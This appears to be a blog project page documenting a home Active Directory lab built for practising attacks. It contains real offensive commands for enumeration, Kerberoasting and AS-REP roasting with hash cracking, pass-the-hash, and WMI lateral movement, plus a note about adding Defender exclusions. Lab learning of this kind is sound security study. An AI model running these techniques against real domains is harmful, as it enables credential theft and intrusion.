+++
date = '2026-10-20T10:00:00+07:00'
draft = false
title = 'Active Directory Lab — Home Lab Setup & Enumeration Practice'
description = 'Building a Windows Server + Active Directory home lab for practicing enumeration, privilege escalation, and Kerberos attacks. Documenting the setup process and learning notes.'
type = 'project'
layout = 'single'
image = '/images/project-ad-assessment.webp'
tags = ['Active Directory', 'Home Lab', 'Windows Server', 'Kerberos', 'BloodHound', 'Learning']
categories = ['Home Lab', 'Learning']
+++

## Overview

Built a **home Active Directory lab** to practice AD enumeration, Kerberos attacks, and privilege escalation techniques in a safe, controlled environment. This project documents the setup process and key learning exercises.

## Lab Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                    VIRTUALBOX NETWORK                       │
│  ┌──────────────┐    ┌──────────────┐    ┌──────────────┐  │
│  │   DC01       │    │   CLIENT01   │    │   ATTACKER   │  │
│  │ Windows      │◄───│ Windows 10   │◄───│ Kali Linux   │  │
│  │ Server 2022  │    │ Domain Joined│    │ (Attacker)   │  │
│  │ DC + DNS     │    │ User: student│    │ Tools:       │  │
│  │ 192.168.56.10│    │ 192.168.56.20│    │ BloodHound,  │  │
│  └──────────────┘    └──────────────┘    │ Rubeus,      │  │
│                                          │ Impacket,    │  │
│                                          │ PowerView    │  │
│                                          └──────────────┘  │
└─────────────────────────────────────────────────────────────┘
```

## Setup Steps

### 1. Domain Controller (DC01)
- Windows Server 2022 Evaluation (180 days)
- Promote to DC: `Install-ADDSForest -DomainName "lab.local"`
- Configure DNS, DHCP (optional)
- Create OU structure: Users, Computers, Servers, Admins
- Create test users: `student`, `svc_sql`, `svc_web`, `admin_tier1`

### 2. Client Machine (CLIENT01)
- Windows 10 Pro
- Join domain: `Add-Computer -DomainName "lab.local" -Credential lab\admin`
- Install RSAT tools for AD management
- Configure as standard user workstation

### 3. Attacker Machine (Kali Linux)
- Kali Linux 2024.x VM
- Tools pre-installed: BloodHound, Impacket, Rubeus (via .NET), PowerView, CrackMapExec
- Network: Host-only adapter (192.168.56.0/24)

## Learning Exercises Completed

### Exercise 1: Basic Enumeration
```powershell
# PowerView basics
Get-NetDomain
Get-NetUser | Select-Object samaccountname, description
Get-NetComputer -OperatingSystem "*Server*"
Get-NetGroup -GroupName "Domain Admins"
```

### Exercise 2: BloodHound Data Collection
```powershell
# SharpHound on domain-joined machine
.\SharpHound.exe -c All -d lab.local --output .\bloodhound
# Transfer ZIP to attacker machine, ingest in BloodHound UI
```

### Exercise 3: Kerberoasting Practice
```powershell
# Rubeus on attacker machine
Rubeus.exe kerberoast /domain:lab.local /user:student /outfile:hashes.kerberoast
# Crack with Hashcat
hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt
```

### Exercise 4: AS-REP Roasting
```powershell
# Find accounts with pre-auth disabled
Get-NetUser -PreAuthNotRequired -Domain lab.local
# Rubeus AS-REP roast
Rubeus.exe asreproast /domain:lab.local /outfile:hashes.asrep
```

### Exercise 5: Local Privilege Escalation (Client)
```powershell
# Seatbelt for local enumeration
.\Seatbelt.exe -group=all
# Check for unquoted service paths, weak permissions, etc.
```

### Exercise 6: Lateral Movement Simulation
```powershell
# Pass-the-Hash with Impacket
pth-winexe -U lab.local/student%aad3b435b51404eeaad3b435b51404ee:hash //CLIENT01 cmd.exe
# WMI lateral movement
wmiexec.py lab.local/student@CLIENT01
```

## Key Concepts Learned

| Concept | Tool | Key Takeaway |
|---------|------|--------------|
| Kerberos Delegation | BloodHound, Rubeus | Unconstrained = dangerous; constrained = safer |
| SPN/Service Accounts | PowerView | SPNs map to service accounts = kerberoast targets |
| Pre-authentication | Rubeus | AS-REP roasting = offline cracking without TGT |
| BloodHound Edges | SharpHound | "MemberOf", "HasSession", "CanRDP" = attack paths |
| Tiered Administration | GPO/OU design | Separation prevents lateral escalation |

## Tools Mastered

- **BloodHound/SharpHound** — Attack path visualization
- **Rubeus** — Kerberos ticket manipulation (kerberoast, AS-REP, ticket injection)
- **Impacket** — Python AD protocols (secretsdump, wmiexec, smbexec)
- **PowerView** — PowerShell AD enumeration
- **CrackMapExec** — Network-wide enumeration & spraying
- **Seatbelt** — Local privilege escalation enumeration

## Challenges Faced

1. **Time sync issues** — Kerberos requires <5 min skew; fixed with `w32tm /resync`
2. **DNS resolution** — Attacker needed DC as DNS server; added to `/etc/resolv.conf`
3. **BloodHound Neo4j** — Memory issues on Kali; increased heap size in config
4. **AV/EDR interference** — Windows Defender blocked Rubeus/SharpHound; added exclusions

## Next Steps

- [ ] Add second domain for trust relationship practice
- [ ] Implement tiered administration (Tier 0/1/2)
- [ ] Practice Golden/Silver Ticket attacks
- [ ] Set up AD CS (Certificate Services) for ESC1-ESC8 practice
- [ ] Automate lab deployment with Packer + Vagrant

## Resources

- [BloodHound Documentation](https://bloodhound.readthedocs.io/)
- [Rubeus Wiki](https://github.com/GhostPack/Rubeus)
- [Impacket Examples](https://github.com/fortra/impacket/tree/master/examples)
- [PowerView Reference](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1)
- [AD Security Handbook](https://adsecurity.org/)

---

*Related: [Active Directory Hardening Guide](../../posts/active-directory-hardening-guide/)*